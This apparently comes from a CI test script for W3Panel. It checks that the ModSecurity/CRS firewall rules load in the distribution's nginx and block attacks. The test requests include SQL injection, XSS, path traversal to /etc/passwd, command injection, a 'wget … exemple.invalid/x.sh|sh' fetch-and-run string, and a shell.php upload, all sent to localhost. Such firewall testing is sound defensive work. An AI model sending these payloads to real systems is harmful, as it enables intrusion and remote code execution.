#!/bin/bash
# check-rules.sh — vérifie que les règles du pare-feu applicatif livrées par W3Panel se
# chargent et bloquent avec le nginx et le module ModSecurity de la distribution (G-135).
#
# Usage (root, dans le conteneur d'un système pris en charge ou sur une machine d'essai ;
# jamais sur un serveur où W3Panel est installé) :
#   packaging/waf/check-rules.sh [--no-install]
#     --no-install   n'installe aucun paquet (nginx, le module et curl sont déjà là)
#
# Pourquoi : le moteur n'est plus compilé avec le paquet, il est celui de la distribution
# (libmodsecurity 3.0.14 sur Debian 13 et Ubuntu 26.04). Une version de CRS peut demander une
# bibliothèque plus récente : la LTS 4.25.2 est refusée par la 3.0.14 (constats des 17 et
# 20 nov. 2026). Avant de publier, la CI lance ce script dans chaque système (tâche
# « waf-rules ») ; un refus de « nginx -t » ou une attaque non bloquée l'arrête.
#
# Étapes : paquets de la distribution ; arbre /usr/share/w3panel/waf produit par
# stage-rules.sh (les mêmes fichiers que le paquet) ; règles chargées au niveau http comme le
# fait w3panel-nginx-modules ; un site d'essai par extension (WordPress, Nextcloud, Drupal),
# écrit comme waf.Render ; un site en HTTP/3 (règle 10011 de W3Panel, G-136) ; « nginx -t » ;
# requêtes normales (200) et attaques (403).
# Tout ce que le script pose est retiré à la fin, et nginx remis dans son état d'avant.
set -euo pipefail

readonly WAF="$(cd "$(dirname "$0")" && pwd)"
readonly SHARE=/usr/share/w3panel
readonly SETTINGS_DIR=/etc/nginx/modsecurity
readonly HTTP_CONF=/etc/nginx/conf.d/w3panel-modsecurity.conf
readonly SITE_CONF=/etc/nginx/sites-enabled/w3panel-check-rules.conf
readonly AUDIT_DIR=/var/log/w3panel/modsecurity
readonly DOCROOT=/var/www/w3panel-check-rules
die() { echo "check-rules : $*" >&2; exit 1; }

install_packages=1
case "${1:-}" in
  "") ;;
  --no-install) install_packages="" ;;
  *) die "option inconnue : $1 (usage : check-rules.sh [--no-install])" ;;
esac
[[ $EUID -eq 0 ]] || die "à lancer en root"
for existing in /usr/lib/w3panel "$SHARE" "$SETTINGS_DIR" "$HTTP_CONF" "$SITE_CONF" "$AUDIT_DIR" "$DOCROOT"; do
  [[ ! -e $existing ]] || die "$existing existe déjà : W3Panel est installé ici, ou un essai précédent n'a pas été nettoyé"
done

if [[ -n $install_packages ]]; then
  export DEBIAN_FRONTEND=noninteractive
  apt-get update -q
  apt-get install -y -q --no-install-recommends nginx libnginx-mod-http-modsecurity curl ca-certificates openssl
fi
export PATH="$PATH:/usr/sbin:/sbin"
for tool in nginx curl dpkg-query openssl; do
  command -v "$tool" >/dev/null || die "$tool introuvable"
done

# shellcheck source=versions
. "$WAF/versions"
library=$(dpkg-query -W -f '${db:Status-Abbrev}|${Package} ${Version}\n' 'libmodsecurity3*' 2>/dev/null | sed -n 's/^ii |//p' | head -n 1)
module=$(dpkg-query -W -f '${Version}' libnginx-mod-http-modsecurity 2>/dev/null || true)
[[ -n $library && -n $module ]] || die "paquets libnginx-mod-http-modsecurity et libmodsecurity3t64 attendus"
nginx_version=$(nginx -v 2>&1 | sed -n 's|^nginx version: nginx/\([0-9.]*\).*|\1|p')
echo "Moteur : nginx $nginx_version, module $module, $library ; règles : CRS $CRS_VERSION"
dpkg --compare-versions "${library##* }" ge "$LIBMODSECURITY_MIN" ||
  die "bibliothèque ${library##* } plus ancienne que la $LIBMODSECURITY_MIN, avec laquelle ces règles ont été essayées"

work=$(mktemp -d)
started_nginx=""
cleanup() {
  rm -f "$HTTP_CONF" "$SITE_CONF"
  rm -rf "$SHARE" "$SETTINGS_DIR" "$AUDIT_DIR" "$DOCROOT" "$work"
  rmdir /var/log/w3panel 2>/dev/null || true
  if [[ -n $started_nginx ]]; then
    nginx -s stop >/dev/null 2>&1 || true
  elif [[ -s /run/nginx.pid ]] && nginx -t >/dev/null 2>&1; then
    nginx -s reload >/dev/null 2>&1 || true
  fi
}
trap cleanup EXIT

# Mêmes fichiers que le paquet.
"$WAF/stage-rules.sh" "$work/stage" >/dev/null
install -d -m 0755 "$SHARE"
cp -r "$work/stage$SHARE/waf" "$SHARE/waf"
install -d -m 0755 "$SETTINGS_DIR"
install -m 0644 "$SHARE/waf/settings.conf" "$SETTINGS_DIR/settings.conf"
install -d -m 0750 "$AUDIT_DIR"
install -d -m 0755 "$DOCROOT"
echo ok >"$DOCROOT/index.html"

# Règles au niveau http, comme w3panel-nginx-modules ; un site par extension, comme waf.Render
# (moteur, journal d'audit, extension activée, une exclusion de règle).
printf '%s\n' "modsecurity off;" "modsecurity_rules_file $SHARE/waf/main.conf;" >"$HTTP_CONF"
: >"$SITE_CONF"
port=18080
declare -A ports=()
for profile in wordpress nextcloud drupal; do
  port=$((port + 1))
  ports[$profile]=$port
  install -m 0600 /dev/null "$AUDIT_DIR/$profile.essai.test.log"
  cat >>"$SITE_CONF" <<EOF
server {
  listen 127.0.0.1:$port;
  server_name $profile.essai.test;
  root $DOCROOT;
  modsecurity on;
  modsecurity_rules '
    SecRuleEngine On
    SecAuditLog $AUDIT_DIR/$profile.essai.test.log
    SecAction "id:1000000,phase:1,pass,nolog,t:none,setvar:tx.$profile-rule-exclusions-plugin_enabled=1"
    SecRule REQUEST_FILENAME "@beginsWith /exclu/" "id:1000001,phase:1,pass,nolog,t:none,ctl:ruleRemoveById=942100"
  ';
}
EOF
done

# Site en HTTP/3 (G-136) : le connecteur de la distribution ne présente pas « :authority » comme
# en-tête Host, et la règle 920280 de CRS refusait toute requête HTTP/3 ; la règle 10011 de
# modsecurity.conf la lève pour ce protocole. Certificat d'essai, jeté à la fin avec $work.
# « reuseport » est nécessaire dès que nginx a plusieurs processus : sans lui, les paquets d'une
# même connexion QUIC arrivent à des processus différents et la requête reste sans réponse
# (échec de la tâche waf-rules sur les machines de GitHub, 20 nov. 2026).
readonly HTTP3_PORT=18443
openssl req -x509 -newkey rsa:2048 -nodes -days 2 -subj "/CN=http3.essai.test" \
  -keyout "$work/http3.key" -out "$work/http3.crt" >/dev/null 2>&1 || die "certificat d'essai : openssl a échoué"
install -m 0600 /dev/null "$AUDIT_DIR/http3.essai.test.log"
cat >>"$SITE_CONF" <<EOF
server {
  listen 127.0.0.1:$HTTP3_PORT ssl;
  listen 127.0.0.1:$HTTP3_PORT quic reuseport;
  server_name http3.essai.test;
  ssl_certificate $work/http3.crt;
  ssl_certificate_key $work/http3.key;
  root $DOCROOT;
  modsecurity on;
  modsecurity_rules '
    SecRuleEngine On
    SecAuditLog $AUDIT_DIR/http3.essai.test.log
  ';
}
EOF

echo "== nginx -t"
if ! output=$(nginx -t 2>&1); then
  printf '%s\n' "$output" >&2
  die "règles refusées par « nginx -t » avec le moteur de ce système"
fi
loaded=$(sed -n 's|.*rules loaded inline/local/remote: \([0-9/]*\)).*|\1|p' <<<"$output" | head -n 1)
echo "   accepté (règles chargées, en ligne/fichiers/distantes : ${loaded:-non affiché})"

if [[ -s /run/nginx.pid ]] && kill -0 "$(cat /run/nginx.pid)" 2>/dev/null; then
  nginx -s reload
else
  nginx
  started_nginx=1
fi
sleep 1

# expect <code attendu> <libellé> <arguments de curl…>
failures=0
expect() {
  local want=$1 label=$2 got
  got=$(curl -s -o /dev/null -w '%{http_code}' --max-time 10 "${@:3}" || true)
  if [[ $got == "$want" ]]; then
    printf '   %-52s %s\n' "$label" "$got"
  else
    printf '   %-52s %s (attendu : %s)\n' "$label" "$got" "$want" >&2
    failures=$((failures + 1))
  fi
}
echo "== requêtes"
for profile in wordpress nextcloud drupal; do
  expect 200 "page normale, extension $profile" "http://127.0.0.1:${ports[$profile]}/"
done
base="http://127.0.0.1:${ports[wordpress]}"
expect 200 "paramètre anodin" "$base/?q=bonjour+le+monde"
expect 403 "injection SQL" "$base/?id=1%27%20OR%20%271%27=%271%27--%20"
expect 403 "XSS" "$base/?q=%3Cscript%3Ealert(1)%3C/script%3E"
expect 403 "lecture de fichier" "$base/?f=../../../../etc/passwd"
expect 403 "commande dans un paramètre" "$base/?c=;cat%20/etc/passwd"
expect 403 "commande dans le chemin" "$base/index.html;wget%20http://exemple.invalid/x.sh%7Csh"
expect 403 "outil d'attaque (sqlmap)" -A "sqlmap/1.8" "$base/"
expect 403 "XML, attaque dans un attribut" -X POST -H "Content-Type: application/xml" \
  --data '<?xml version="1.0"?><a b="&lt;script&gt;alert(1)&lt;/script&gt;">x</a>' "$base/"
expect 403 "JSON, injection SQL" -X POST -H "Content-Type: application/json" \
  --data '{"id":"1 UNION SELECT password FROM users--"}' "$base/"
expect 403 "envoi d'un fichier .php" -X POST -F "f=@/etc/hostname;filename=shell.php" "$base/"

# HTTP/3 : une requête normale passe (règle 10011), une attaque reste refusée ; la même adresse
# en HTTP/1.1 sert de témoin. Un curl sans HTTP/3 ne peut pas faire l'essai : il est signalé.
https="https://http3.essai.test:$HTTP3_PORT"
tls=(-k --resolve "http3.essai.test:$HTTP3_PORT:127.0.0.1")
expect 200 "HTTPS (HTTP/1.1), page normale" "${tls[@]}" --http1.1 "$https/"
curl_features=$(curl -V)
if grep -qw HTTP3 <<<"$curl_features"; then
  expect 200 "HTTP/3, page normale" "${tls[@]}" --http3-only "$https/"
  expect 403 "HTTP/3, lecture de fichier" "${tls[@]}" --http3-only "$https/?f=../../../../etc/passwd"
  expect 403 "HTTP/3, injection SQL" "${tls[@]}" --http3-only "$https/?id=1%27%20OR%20%271%27=%271%27--%20"
else
  echo "   HTTP/3 : NON ESSAYÉ, le curl de ce système ne le parle pas" >&2
fi

((failures == 0)) || die "$failures requête(s) sans le résultat attendu"
echo "Règles CRS $CRS_VERSION acceptées et efficaces avec nginx $nginx_version et $library."
